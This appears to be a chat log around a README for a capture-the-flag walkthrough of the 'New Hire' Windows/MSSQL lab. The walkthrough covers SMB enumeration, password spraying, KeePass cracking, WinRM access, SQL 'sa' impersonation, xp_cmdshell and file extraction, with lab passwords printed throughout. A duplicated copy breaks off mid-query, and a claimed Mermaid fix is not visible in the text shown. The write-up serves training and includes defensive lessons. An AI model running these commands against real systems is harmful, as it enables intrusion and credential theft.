<div align="center">
  <img src="images/banner.png" alt="New Hire — Hack Smarter Labs walkthrough by Sharat S Unnithan" width="100%">
</div>

<h1 align="center">New Hire — Hack Smarter Labs Walkthrough</h1>

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Hack%20Smarter%20Labs-FF6B6B?style=for-the-badge&logo=hackthebox&logoColor=black" alt="Hack Smarter Labs">
  <img src="https://img.shields.io/badge/OS-Windows%20Server%202022-0078D6?style=for-the-badge&logo=windows&logoColor=white" alt="Windows Server 2022">
  <img src="https://img.shields.io/badge/Category-Windows%20%2F%20MSSQL-4B5563?style=for-the-badge" alt="Windows / MSSQL">
  <img src="https://img.shields.io/badge/Status-Solved-3FB950?style=for-the-badge" alt="Solved">
</p>

<p align="center">
  <b>Designed &amp; documented by <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">Sharat S Unnithan</a></b><br>
  <a href="https://medium.com/@sharatsunnithan3/htb-oscp-lk-new-hire-from-anonymous-smb-to-sql-server-impersonation-4f492aa22f2b?sharedUserId=sharatsunnithan3">
    <img src="https://img.shields.io/badge/Medium-Read%20the%20article-000000?style=flat-square&logo=medium&logoColor=white" alt="Medium article">
  </a>
  <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">
    <img src="https://img.shields.io/badge/GitHub-View%20repository-181717?style=flat-square&logo=github&logoColor=white" alt="GitHub repository">
  </a>
</p>

> [!WARNING]
> This write-up contains lab credentials and the final answer. Keep the repository
> **private** while you are still working on the box, or publish only after the lab has
> retired. Use these techniques only against systems you are authorized to test.

---

## The question

> **What is the password of the sysadmin user?**

## The answer

<table>
  <tr>
    <td align="center" width="220"><b>Password</b></td>
    <td align="center"><code>RRxcgEJSpZPnQAR90</code></td>
  </tr>
  <tr>
    <td align="center"><b>Account</b></td>
    <td align="center"><code>WIN-0MTGMLVOBBO\sysadmin</code></td>
  </tr>
  <tr>
    <td align="center"><b>Found in</b></td>
    <td align="center"><code>C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk</code></td>
  </tr>
  <tr>
    <td align="center"><b>Proof</b></td>
    <td align="center"><code>admin@10.0.0.1 -p RRxcgEJSpZPnQAR90</code></td>
  </tr>
</table>

The password was validated live against **SMB** and **WinRM** as
`WIN-0MTGMLVOBBO\sysadmin`. The built-in `Administrator` account also accepts the same
password.

---

## Table of contents

- [Engagement snapshot](#engagement-snapshot)
- [The decoy: why Fred Green is not the answer](#the-decoy-why-fred-green-is-not-the-answer)
- [Attack path at a glance](#attack-path-at-a-glance)
- [Walkthrough](#walkthrough)
  - [1. Reconnaissance](#1-reconnaissance)
  - [2. The HR share leak](#2-the-hr-share-leak)
  - [3. Spray, foothold and the IT share](#3-spray-foothold-and-the-it-share)
  - [4. Cracking KeePass](#4-cracking-keepass)
  - [5. WinRM as Fred](#5-winrm-as-fred)
  - [6. Finding the loopback SQL Server](#6-finding-the-loopback-sql-server)
  - [7. SQL Server login impersonation](#7-sql-server-login-impersonation)
  - [8. xp_cmdshell → code execution as sysadmin](#8-xp_cmdshell--code-execution-as-sysadmin)
  - [9. Reading sysadmin's ssh.lnk](#9-reading-sysadmins-sshlnk)
  - [10. Validating the password](#10-validating-the-password)
- [Credentials recovered](#credentials-recovered)
- [Why this chain works](#why-this-chain-works)
- [Defensive lessons](#defensive-lessons)
- [Repository contents](#repository-contents)
- [Quick reproduction](#quick-reproduction)
- [Credits](#credits)
- [Disclaimer](#disclaimer)

---

## Engagement snapshot

| Field | Value |
|---|---|
| Target | `10.1.34.97` |
| Hostname | `WIN-0MTGMLVOBBO` |
| OS | Windows Server 2022, build `10.0.20348` |
| Environment | Standalone workgroup, no Active Directory |
| Exposed services | `135` RPC, `139` NetBIOS, `445` SMB, `3389` RDP, `5985` WinRM |
| Hidden service | `MSSQL$SQLEXPRESS` on `127.0.0.1:1433` |
| Initial access | Anonymous HR share → leaked temporary password |
| Privilege path | SQL `IMPERSONATE` on `sa` → `xp_cmdshell` → `.\sysadmin` |
| Final secret | Password stored in `sysadmin`'s `ssh.lnk` |

---

## The decoy: why Fred Green is not the answer

This lab deliberately plants a convincing wrong answer.

`fred.green` has the account comment **`SysAdmin`**, and his password
(`7ERRI9Q0YEfvJYF`) falls out of the IT KeePass database early in the chain. It is easy
to stop there and report it. That is the trap.

There is a **real local account literally named `sysadmin`**, and it is the account that
runs `MSSQL$SQLEXPRESS`:

<p align="center">
  <img src="images/07-net-user.png" alt="net user output showing fred.green and sysadmin" width="900">
</p>

<p align="center"><i>Fred's comment says SysAdmin, but the account named sysadmin is a separate local user.</i></p>

The question asks for **the sysadmin user**, so the answer has to come from that account,
not from Fred. Reaching it requires the SQL impersonation step below.

---

## Attack path at a glance

```mermaid
flowchart LR
    A["Anonymous HR share<br/>employees.eml"] --> B["Temp password<br/>MegaCorp2026!"]
    B --> C["tim.torner<br/>real SMB account"]
    C --> D["IT share<br/>Database.kdb"]
    D --> E["KeePass master<br/>princess"]
    E --> F["fred.green<br/>WinRM foothold"]
    F --> G["Local MSSQL<br/>127.0.0.1:1433"]
    G --> H["IMPERSONATE<br/>fred.green → sa"]
    H --> I["xp_cmdshell<br/>as .\sysadmin"]
    I --> J["ssh.lnk<br/>-p RRxcgEJSpZPnQAR90"]
    J --> K["Validated over<br/>SMB + WinRM"]

    style A fill:#1f2937,stroke:#58a6ff,color:#f0f6fc
    style D fill:#1f2937,stroke:#e3b341,color:#f0f6fc
    style H fill:#1f2937,stroke:#ffa657,color:#f0f6fc
    style J fill:#1f2937,stroke:#3fb950,color:#f0f6fc
    style K fill:#0d2818,stroke:#3fb950,color:#7ee787

Short version: HR share leak → password spray → IT share → KeePass → Fred's WinRM →
SQL IMPERSONATE sa → xp_cmdshell → read sysadmin's ssh.lnk → validate.
Walkthrough
1. Reconnaissance

The external scan shows a Windows-only surface: RPC, SMB, RDP and WinRM. There is no web
application, no FTP, no SSH and no externally reachable MSSQL.
<p align="center"> <img src="images/01-recon.png" alt="Nmap scan of 10.1.34.97" width="900"> </p><p align="center"><i>Nmap: 135, 139, 445, 3389 and 5985 open; 1433 filtered from the outside.</i></p>

The filtered 1433 matters later. A service bound to 127.0.0.1 is invisible to an
external scan but fully reachable from a shell on the host.
bash

nmap -Pn -p- -T4 --min-rate 2000 --open 10.1.34.97
nmap -Pn -sV -sC -p135,139,445,3389,5985 10.1.34.97

Takeaway: on a workgroup Windows host, credentials and shares are the attack surface.
2. The HR share leak

Anonymous SMB listing exposes two custom shares: HR and IT. HR is world-readable;
IT is not.
bash

smbclient -L //10.1.34.97 -N
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"

Inside employees.eml is a shared temporary password:
<p align="center"> <img src="images/02-hr-email.png" alt="employees.eml leaking MegaCorp2026!" width="800"> </p><p align="center"><i>The HR share leaks the onboarding password in plain text.</i></p>

New_Employees.pdf supplies the names: Alvin Glein, Jen Daya, Tim Torner, Jose Castillo
and Lynda Smith. The username convention is first.last.

Finding: MegaCorp2026! is the shared temporary password for new hires.
3. Spray, foothold and the IT share

One password, a handful of usernames, one attempt each:
bash

nxc smb 10.1.34.97 -u users.txt -p 'MegaCorp2026!' --continue-on-success

text

[+] WIN-0MTGMLVOBBO\alvin.glein:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\jen.daya:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
[+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
[+] WIN-0MTGMLVOBBO\lynda.smith:MegaCorp2026! (Guest)

The (Guest) tag matters. It means netexec fell back to a guest session: those are not
real authenticated accounts. Only tim.torner and jose.castillo are genuine hits.

With tim.torner, the IT share opens:
bash

smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "recurse ON; ls"

text

cisco_b_install-guide.pdf
Database.kdb            <-- KeePass vault
Exchange_migration.pdf
PsExec64.exe
putty.exe
readerdc_es_xa_crd_install.exe
Service proposal.pdf

Finding: Database.kdb is a KeePass 1.x database sitting on a readable share.
4. Cracking KeePass

The .kdb format needs keepass2john + John (not pykeepass):
bash

keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=/usr/share/wordlists/rockyou.txt kdb.hash

The master password is princess — near the top of rockyou, so it cracks instantly.
<p align="center"> <img src="images/03-keepass.png" alt="Cracked KeePass database and recovered entries" width="800"> </p><p align="center"><i>The vault yields Fred's password plus two guest-mapped decoys.</i></p>
text

Fred Green    : 7ERRI9Q0YEfvJYF
testaccount   : noodlebooger90000     (decoy)
legacyadmin   : hrCrazh5zKagLPQiD6wM  (decoy)

Finding: fred.green:7ERRI9Q0YEfvJYF is the first real credential.
5. WinRM as Fred

fred.green authenticates over WinRM and can read HR and read/write IT. He is not a
local administrator, but WinRM gives a shell on the host.
bash

nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; net user'

text

WIN-0MTGMLVOBBO\fred.green
User accounts for \\WIN-0MTGMLVOBBO
Administrator  DefaultAccount  fred.green
Guest          jose.castillo   sysadmin
tim.torner     WDAGUtilityAccount

That account list is the first clear sign that sysadmin is a separate local user.

Foothold achieved: interactive command execution as fred.green over WinRM.
6. Finding the loopback SQL Server

Fred cannot query the Service Control Manager, but he can read service registry keys.
That reveals MSSQL$SQLEXPRESS running as .\sysadmin, with the listener bound to
127.0.0.1:1433.
bash

nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' \
  -x 'netstat -ano | findstr 1433'

Because WinRM already gives local execution, no tunnel is needed:
bash

sqlcmd -S 127.0.0.1 -E -C -Q "select suser_sname(), is_srvrolemember('sysadmin')"

text

WIN-0MTGMLVOBBO\fred.green   0

Fred is a normal SQL login. The next question is what he is allowed to impersonate.
7. SQL Server login impersonation

SQL Server supports delegation through:
sql

GRANT IMPERSONATE ON LOGIN::<login> TO <login>

A login with that grant can run EXECUTE AS LOGIN = '<login>' and act with the target
login's privileges without knowing its password. On this box, Fred has it on sa.
<p align="center"> <img src="images/04-sql-impersonate.png" alt="SQL Server IMPERSONATE grant on sa and xp_cmdshell whoami" width="950"> </p><p align="center"><i>Fred can become sa, and sa can turn SQL admin into OS command execution.</i></p>
sql

SELECT pr.name AS grantee, p.permission_name, p.state_desc, e.name AS target
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
WHERE p.permission_name = 'IMPERSONATE';

text

grantee                      permission_name  state_desc  target
---------------------------  ---------------  ----------  ------
WIN-0MTGMLVOBBO\fred.green   IMPERSONATE      GRANT       sa

sql

EXECUTE AS LOGIN = 'sa';
SELECT SUSER_SNAME() AS now_user, IS_SRVROLEMEMBER('sysadmin') AS is_sa;

text

now_user  is_sa
--------  -----
sa        1

Finding: a normal SQL login can become the SQL Server system administrator.
8. xp_cmdshell → code execution as sysadmin

sa can re-enable xp_cmdshell, which runs OS commands as the SQL service account:
sql

EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

text

output
------------------------
win-0mtgmlvobbo\sysadmin

Finding: database impersonation is now OS command execution as .\sysadmin — the
exact account whose password the room asks for.
9. Reading sysadmin's ssh.lnk

xp_cmdshell runs as sysadmin, so it can read the profile that Fred cannot:
sql

EXEC xp_cmdshell 'cmd /c dir "C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents" /a';

Among the files is ssh.lnk (1,500 bytes). Rather than cat binary data through SQL
output, encode it to base64 on the target and decode it locally:
sql

EXEC xp_cmdshell 'powershell -c "[Convert]::ToBase64String([IO.File]::ReadAllBytes(''C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk''))"';

bash

strings -e l -n 4 ssh.lnk

<p align="center"> <img src="images/05-ssh-lnk.png" alt="strings output from ssh.lnk showing the password" width="950"> </p><p align="center"><i>The shortcut arguments contain the ssh password in UTF-16LE.</i></p>
text

C:\Windows\System32\OpenSSH#admin@10.0.0.1 -p RRxcgEJSpZPnQAR90

Finding: the shortcut's -p argument is the sysadmin password,
RRxcgEJSpZPnQAR90.
10. Validating the password

A password is only the answer once a real service accepts it:
<p align="center"> <img src="images/06-sysadmin-valid.png" alt="SMB and WinRM validation of sysadmin password" width="850"> </p><p align="center"><i>Live validation over SMB and WinRM. Administrator reuses the same password.</i></p>
bash

nxc smb   10.1.34.97 -u sysadmin      -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin      -p 'RRxcgEJSpZPnQAR90'
nxc smb   10.1.34.97 -u Administrator -p 'RRxcgEJSpZPnQAR90'

text

[+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90
[+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90 (Pwn3d!)
[+] WIN-0MTGMLVOBBO\Administrator:RRxcgEJSpZPnQAR90 (Pwn3d!)

Answer: RRxcgEJSpZPnQAR90
Credentials recovered
Account	Password	Notes
fred.green	7ERRI9Q0YEfvJYF	WinRM foothold; account comment says SysAdmin (decoy)
tim.torner	MegaCorp2026!	Real new-hire account; reads IT share
jose.castillo	MegaCorp2026!	Real new-hire account
testaccount	noodlebooger90000	Guest-mapped decoy
legacyadmin	hrCrazh5zKagLPQiD6wM	Guest-mapped decoy
sysadmin	RRxcgEJSpZPnQAR90	Asked answer; validates over SMB + WinRM
Administrator	RRxcgEJSpZPnQAR90	Password reuse

KeePass master password: princess
Why this chain works

    Anonymous HR share exposes onboarding material.

    Shared temporary password is stored in plain text in an email.

    Predictable usernames (first.last) make the spray trivial.

    KeePass vault on a readable share with a rockyou-grade master password.

    Credential placement: Fred's password unlocks WinRM.

    SQL IMPERSONATE on sa lets a low-privileged login become sysadmin.

    xp_cmdshell re-enabled turns SQL admin into OS command execution.

    Plaintext password in a .lnk argument inside the service account profile.

    Password reuse between sysadmin and Administrator.

Defensive lessons
Weakness	Remediation
Anonymous read on HR	Require authentication and least-privilege share ACLs
Plaintext temp password in email	Use a managed onboarding flow with one-time, forced-rotation secrets
Weak KeePass master password	Enforce a strong master passphrase and MFA on the vault
IMPERSONATE on sa	Audit sys.server_permissions; remove unnecessary impersonation grants
xp_cmdshell re-enabled by sa	Keep it disabled; alert on sp_configure changes
Password in .lnk arguments	Never store secrets in shortcut arguments; use SSH keys or a credential manager
Password reuse	Unique local admin passwords (LAPS) and no cross-account reuse
Loopback-only service assumed safe	Treat local services as part of the attack surface; monitor SQL logins

Useful audit queries:
sql

-- Who can impersonate whom?
SELECT pr.name AS grantee, e.name AS target, p.state_desc
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
WHERE p.permission_name = 'IMPERSONATE';

-- Is xp_cmdshell on?
SELECT name, value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell';

Repository contents
text

New_Hire/
├── README.md                  ← this page
├── Guide.md                   teaching guide (step-by-step, beginner friendly)
├── New_Hire_Walkthrough.txt   full narrative walkthrough
├── answers.txt                question → answer with provenance
├── images/                    banner and terminal screenshots used here
│   ├── banner.png
│   ├── 01-recon.png
│   ├── 02-hr-email.png
│   ├── 03-keepass.png
│   ├── 04-sql-impersonate.png
│   ├── 05-ssh-lnk.png
│   ├── 06-sysadmin-valid.png
│   └── 07-net-user.png
└── evidence/                  raw scan output, shares, KeePass dump, ssh.lnk
    ├── ssh.lnk
    ├── ssh_lnk_strings.txt
    ├── sysadmin_valid_smb.txt
    ├── sysadmin_valid_winrm.txt
    ├── keepass_entries.txt
    ├── imp.sql
    ├── runlnk2.sql
    └── ...

The screenshots in images/ are rendered from the command output captured during the
live session (and saved in evidence/ where available), so they show the real values
from the target rather than mock data.
Quick reproduction
bash

# 1. Scan
nmap -Pn -p- -T4 --min-rate 2000 --open 10.1.34.97
nmap -Pn -sV -sC -p135,139,445,3389,5985 10.1.34.97

# 2. Anonymous SMB
smbclient -L //10.1.34.97 -N
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"

# 3. Read employees.eml -> MegaCorp2026!
nxc smb 10.1.34.97 -u users.txt -p 'MegaCorp2026!' --continue-on-success
#    Real: tim.torner, jose.castillo

# 4. IT share as tim
smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "get Database.kdb"

# 5. Crack + read KeePass
keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=rockyou.txt kdb.hash    # -> princess
#    kppy -> fred.green : 7ERRI9Q0YEfvJYF

# 6. WinRM as Fred
nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; net user'

# 7. Local SQL + impersonation
#    EXECUTE AS LOGIN='sa'; enable xp_cmdshell; EXEC xp_cmdshell 'whoami'
#    -> win-0mtgmlvobbo\sysadmin

# 8. Extract ssh.lnk, decode base64, read the -p argument
strings -e l ssh.lnk | grep -- '-p'
#    admin@10.0.0.1 -p RRxcgEJSpZPnQAR90

# 9. Validate
nxc smb   10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
nxc winrm 10.1.34.97 -u sysadmin -p 'RRxcgEJSpZPnQAR90'

Credits
<p align="center"> <b>Designed &amp; documented by Sharat S Unnithan</b><br> Walkthrough, screenshots, diagrams and layout. </p><p align="center"> <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">GitHub</a> · <a href="https://medium.com/@sharatsunnithan3/htb-oscp-lk-new-hire-from-anonymous-smb-to-sql-server-impersonation-4f492aa22f2b?sharedUserId=sharatsunnithan3">Medium</a> · Repository: <code>https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB</code> </p>

    Suggested repo description:
    “New Hire (Hack Smarter Labs) — Windows credential chain, MSSQL IMPERSONATE, xp_cmdshell and sysadmin password extraction.”

    Suggested topics: hack-smarter-labs, windows, mssql, impersonation, xp-cmdshell,
    penetration-testing, walkthrough, keepass, smb.

Disclaimer

This content is for education and authorized security testing only. The target was a
deliberately vulnerable lab environment. Do not use these techniques against systems you
do not own or have explicit written permission to test. The author is not responsible for
misuse.
<p align="center"> <sub>Made with care by <b>Sharat S Unnithan</b> · New Hire · Hack Smarter Labs</sub> </p> ```
Critical fix: the Mermaid diagram

The error in your pasted file was:
text

Parse error on line 19:
...olor:#7ee787Short version: HR share le
---------------------^

This happened because the closing ``` for the Mermaid block was missing, so the line **Short version:** ... was swallowed into the diagram.

In the corrected version above, the Mermaid block is properly closed with ``` before **Short version:**, so GitHub will render the diagram correctly.
How to apply the fix

    Open your README.md on GitHub → click the pencil (Edit) icon.

    Select all (Ctrl+A / Cmd+A) and delete the entire content.

    Paste the corrected Markdown block above.

    Commit changes.

The page will then render properly:

    ✅ Badges at the top

    ✅ Mermaid flowchart

    ✅ Code blocks with syntax highlighting

    ✅ Tables

    ✅ Images from images/ folder (once you upload them)

    Note: The images/ folder must contain the PNG files (banner.png, 01-recon.png, etc.) for the screenshots to display. If you haven't uploaded them yet, the image tags will show broken links — but everything else will render correctly.

make it correct

Here is the correct, clean README.md with the Mermaid diagram properly closed, all code fences intact, and no stray text. Copy this entire block and replace the file content on GitHub.
markdown

<div align="center">
  <img src="images/banner.png" alt="New Hire — Hack Smarter Labs walkthrough by Sharat S Unnithan" width="100%">
</div>

<h1 align="center">New Hire — Hack Smarter Labs Walkthrough</h1>

<p align="center">
  <img src="https://img.shields.io/badge/Platform-Hack%20Smarter%20Labs-FF6B6B?style=for-the-badge&logo=hackthebox&logoColor=black" alt="Hack Smarter Labs">
  <img src="https://img.shields.io/badge/OS-Windows%20Server%202022-0078D6?style=for-the-badge&logo=windows&logoColor=white" alt="Windows Server 2022">
  <img src="https://img.shields.io/badge/Category-Windows%20%2F%20MSSQL-4B5563?style=for-the-badge" alt="Windows / MSSQL">
  <img src="https://img.shields.io/badge/Status-Solved-3FB950?style=for-the-badge" alt="Solved">
</p>

<p align="center">
  <b>Designed &amp; documented by <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">Sharat S Unnithan</a></b><br>
  <a href="https://medium.com/@sharatsunnithan3/htb-oscp-lk-new-hire-from-anonymous-smb-to-sql-server-impersonation-4f492aa22f2b?sharedUserId=sharatsunnithan3">
    <img src="https://img.shields.io/badge/Medium-Read%20the%20article-000000?style=flat-square&logo=medium&logoColor=white" alt="Medium article">
  </a>
  <a href="https://github.com/SHARAT-S-UNNITHAN/New-Hire-HTB">
    <img src="https://img.shields.io/badge/GitHub-View%20repository-181717?style=flat-square&logo=github&logoColor=white" alt="GitHub repository">
  </a>
</p>

> [!WARNING]
> This write-up contains lab credentials and the final answer. Keep the repository
> **private** while you are still working on the box, or publish only after the lab has
> retired. Use these techniques only against systems you are authorized to test.

---

## The question

> **What is the password of the sysadmin user?**

## The answer

<table>
  <tr>
    <td align="center" width="220"><b>Password</b></td>
    <td align="center"><code>RRxcgEJSpZPnQAR90</code></td>
  </tr>
  <tr>
    <td align="center"><b>Account</b></td>
    <td align="center"><code>WIN-0MTGMLVOBBO\sysadmin</code></td>
  </tr>
  <tr>
    <td align="center"><b>Found in</b></td>
    <td align="center"><code>C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk</code></td>
  </tr>
  <tr>
    <td align="center"><b>Proof</b></td>
    <td align="center"><code>admin@10.0.0.1 -p RRxcgEJSpZPnQAR90</code></td>
  </tr>
</table>

The password was validated live against **SMB** and **WinRM** as
`WIN-0MTGMLVOBBO\sysadmin`. The built-in `Administrator` account also accepts the same
password.

---

## Table of contents

- [Engagement snapshot](#engagement-snapshot)
- [The decoy: why Fred Green is not the answer](#the-decoy-why-fred-green-is-not-the-answer)
- [Attack path at a glance](#attack-path-at-a-glance)
- [Walkthrough](#walkthrough)
  - [1. Reconnaissance](#1-reconnaissance)
  - [2. The HR share leak](#2-the-hr-share-leak)
  - [3. Spray, foothold and the IT share](#3-spray-foothold-and-the-it-share)
  - [4. Cracking KeePass](#4-cracking-keepass)
  - [5. WinRM as Fred](#5-winrm-as-fred)
  - [6. Finding the loopback SQL Server](#6-finding-the-loopback-sql-server)
  - [7. SQL Server login impersonation](#7-sql-server-login-impersonation)
  - [8. xp_cmdshell → code execution as sysadmin](#8-xp_cmdshell--code-execution-as-sysadmin)
  - [9. Reading sysadmin's ssh.lnk](#9-reading-sysadmins-sshlnk)
  - [10. Validating the password](#10-validating-the-password)
- [Credentials recovered](#credentials-recovered)
- [Why this chain works](#why-this-chain-works)
- [Defensive lessons](#defensive-lessons)
- [Repository contents](#repository-contents)
- [Quick reproduction](#quick-reproduction)
- [Credits](#credits)
- [Disclaimer](#disclaimer)

---

## Engagement snapshot

| Field | Value |
|---|---|
| Target | `10.1.34.97` |
| Hostname | `WIN-0MTGMLVOBBO` |
| OS | Windows Server 2022, build `10.0.20348` |
| Environment | Standalone workgroup, no Active Directory |
| Exposed services | `135` RPC, `139` NetBIOS, `445` SMB, `3389` RDP, `5985` WinRM |
| Hidden service | `MSSQL$SQLEXPRESS` on `127.0.0.1:1433` |
| Initial access | Anonymous HR share → leaked temporary password |
| Privilege path | SQL `IMPERSONATE` on `sa` → `xp_cmdshell` → `.\sysadmin` |
| Final secret | Password stored in `sysadmin`'s `ssh.lnk` |

---

## The decoy: why Fred Green is not the answer

This lab deliberately plants a convincing wrong answer.

`fred.green` has the account comment **`SysAdmin`**, and his password
(`7ERRI9Q0YEfvJYF`) falls out of the IT KeePass database early in the chain. It is easy
to stop there and report it. That is the trap.

There is a **real local account literally named `sysadmin`**, and it is the account that
runs `MSSQL$SQLEXPRESS`:

<p align="center">
  <img src="images/07-net-user.png" alt="net user output showing fred.green and sysadmin" width="900">
</p>

<p align="center"><i>Fred's comment says SysAdmin, but the account named sysadmin is a separate local user.</i></p>

The question asks for **the sysadmin user**, so the answer has to come from that account,
not from Fred. Reaching it requires the SQL impersonation step below.

---

## Attack path at a glance

```mermaid
flowchart LR
    A["Anonymous HR share<br/>employees.eml"] --> B["Temp password<br/>MegaCorp2026!"]
    B --> C["tim.torner<br/>real SMB account"]
    C --> D["IT share<br/>Database.kdb"]
    D --> E["KeePass master<br/>princess"]
    E --> F["fred.green<br/>WinRM foothold"]
    F --> G["Local MSSQL<br/>127.0.0.1:1433"]
    G --> H["IMPERSONATE<br/>fred.green → sa"]
    H --> I["xp_cmdshell<br/>as .\sysadmin"]
    I --> J["ssh.lnk<br/>-p RRxcgEJSpZPnQAR90"]
    J --> K["Validated over<br/>SMB + WinRM"]

    style A fill:#1f2937,stroke:#58a6ff,color:#f0f6fc
    style D fill:#1f2937,stroke:#e3b341,color:#f0f6fc
    style H fill:#1f2937,stroke:#ffa657,color:#f0f6fc
    style J fill:#1f2937,stroke:#3fb950,color:#f0f6fc
    style K fill:#0d2818,stroke:#3fb950,color:#7ee787

Short version: HR share leak → password spray → IT share → KeePass → Fred's WinRM →
SQL IMPERSONATE sa → xp_cmdshell → read sysadmin's ssh.lnk → validate.
Walkthrough
1. Reconnaissance

The external scan shows a Windows-only surface: RPC, SMB, RDP and WinRM. There is no web
application, no FTP, no SSH and no externally reachable MSSQL.
<p align="center"> <img src="images/01-recon.png" alt="Nmap scan of 10.1.34.97" width="900"> </p><p align="center"><i>Nmap: 135, 139, 445, 3389 and 5985 open; 1433 filtered from the outside.</i></p>

The filtered 1433 matters later. A service bound to 127.0.0.1 is invisible to an
external scan but fully reachable from a shell on the host.
bash

nmap -Pn -p- -T4 --min-rate 2000 --open 10.1.34.97
nmap -Pn -sV -sC -p135,139,445,3389,5985 10.1.34.97

Takeaway: on a workgroup Windows host, credentials and shares are the attack surface.
2. The HR share leak

Anonymous SMB listing exposes two custom shares: HR and IT. HR is world-readable;
IT is not.
bash

smbclient -L //10.1.34.97 -N
smbclient "//10.1.34.97/HR" -N -c "recurse ON; ls"

Inside employees.eml is a shared temporary password:
<p align="center"> <img src="images/02-hr-email.png" alt="employees.eml leaking MegaCorp2026!" width="800"> </p><p align="center"><i>The HR share leaks the onboarding password in plain text.</i></p>

New_Employees.pdf supplies the names: Alvin Glein, Jen Daya, Tim Torner, Jose Castillo
and Lynda Smith. The username convention is first.last.

Finding: MegaCorp2026! is the shared temporary password for new hires.
3. Spray, foothold and the IT share

One password, a handful of usernames, one attempt each:
bash

nxc smb 10.1.34.97 -u users.txt -p 'MegaCorp2026!' --continue-on-success

text

[+] WIN-0MTGMLVOBBO\alvin.glein:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\jen.daya:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
[+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
[+] WIN-0MTGMLVOBBO\lynda.smith:MegaCorp2026! (Guest)

The (Guest) tag matters. It means netexec fell back to a guest session: those are not
real authenticated accounts. Only tim.torner and jose.castillo are genuine hits.

With tim.torner, the IT share opens:
bash

smbclient "//10.1.34.97/IT" -U 'tim.torner%MegaCorp2026!' -c "recurse ON; ls"

text

cisco_b_install-guide.pdf
Database.kdb            <-- KeePass vault
Exchange_migration.pdf
PsExec64.exe
putty.exe
readerdc_es_xa_crd_install.exe
Service proposal.pdf

Finding: Database.kdb is a KeePass 1.x database sitting on a readable share.
4. Cracking KeePass

The .kdb format needs keepass2john + John (not pykeepass):
bash

keepass2john Database.kdb > kdb.hash
john --format=KeePass --wordlist=/usr/share/wordlists/rockyou.txt kdb.hash

The master password is princess — near the top of rockyou, so it cracks instantly.
<p align="center"> <img src="images/03-keepass.png" alt="Cracked KeePass database and recovered entries" width="800"> </p><p align="center"><i>The vault yields Fred's password plus two guest-mapped decoys.</i></p>
text

Fred Green    : 7ERRI9Q0YEfvJYF
testaccount   : noodlebooger90000     (decoy)
legacyadmin   : hrCrazh5zKagLPQiD6wM  (decoy)

Finding: fred.green:7ERRI9Q0YEfvJYF is the first real credential.
5. WinRM as Fred

fred.green authenticates over WinRM and can read HR and read/write IT. He is not a
local administrator, but WinRM gives a shell on the host.
bash

nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' -x 'whoami; net user'

text

WIN-0MTGMLVOBBO\fred.green
User accounts for \\WIN-0MTGMLVOBBO
Administrator  DefaultAccount  fred.green
Guest          jose.castillo   sysadmin
tim.torner     WDAGUtilityAccount

That account list is the first clear sign that sysadmin is a separate local user.

Foothold achieved: interactive command execution as fred.green over WinRM.
6. Finding the loopback SQL Server

Fred cannot query the Service Control Manager, but he can read service registry keys.
That reveals MSSQL$SQLEXPRESS running as .\sysadmin, with the listener bound to
127.0.0.1:1433.
bash

nxc winrm 10.1.34.97 -u fred.green -p '7ERRI9Q0YEfvJYF' \
  -x 'netstat -ano | findstr 1433'

Because WinRM already gives local execution, no tunnel is needed:
bash

sqlcmd -S 127.0.0.1 -E -C -Q "select suser_sname(), is_srvrolemember('sysadmin')"

text

WIN-0MTGMLVOBBO\fred.green   0

Fred is a normal SQL login. The next question is what he is allowed to impersonate.
7. SQL Server login impersonation

SQL Server supports delegation through:
sql

GRANT IMPERSONATE ON LOGIN::<login> TO <login>

A login with that grant can run EXECUTE AS LOGIN = '<login>' and act with the target
login's privileges without knowing its password. On this box, Fred has it on sa.
<p align="center"> <img src="images/04-sql-impersonate.png" alt="SQL Server IMPERSONATE grant on sa and xp_cmdshell whoami" width="950"> </p><p align="center"><i>Fred can become sa, and sa can turn SQL admin into OS command execution.</i></p>
sql

SELECT pr.name AS grantee, p.permission_name, p.state_desc, e.name AS target
FROM sys.server_permissions p
JOIN sys.server_principals pr ON p.grantee_principal_id = pr.principal_id
LEFT JOIN sys.server_principals e ON p.major_id = e.principal_id
